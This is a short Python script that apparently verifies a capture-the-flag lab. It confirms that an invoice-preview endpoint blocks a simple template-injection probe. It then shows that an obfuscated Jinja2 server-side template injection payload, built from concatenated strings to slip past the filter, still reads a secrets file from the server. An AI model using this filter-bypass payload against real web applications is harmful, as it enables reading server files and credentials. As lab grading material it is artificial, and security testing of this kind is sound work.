import json
import os
import urllib.error
import urllib.request


def _post(proxy_url: str, lab_host: str, footer: str) -> tuple[int, dict]:
    req = urllib.request.Request(
        f"{proxy_url}/api/invoice/preview",
        data=json.dumps({"company": "QA", "amount": "10.00", "footer": footer}).encode("utf-8"),
        headers={"Host": lab_host, "Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as he:
        return he.code, json.loads(he.read().decode("utf-8"))


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "ssti-sandbox.labs.localhost")

    code, _ = _post(proxy_url, lab_host, "{{ 7*7 }}")
    assert code == 400

    payload = "{% set g = lipsum|attr('_'~'_globals_'~'_') %}{% set b = g['_'~'_builtins_'~'_'] %}{% print(b['op'~'en']('/run/secrets/eh_flag').read()) %}"
    code2, body2 = _post(proxy_url, lab_host, payload)
    assert code2 == 200
    assert "EH{" in body2["rendered"]


if __name__ == "__main__":
    verify()
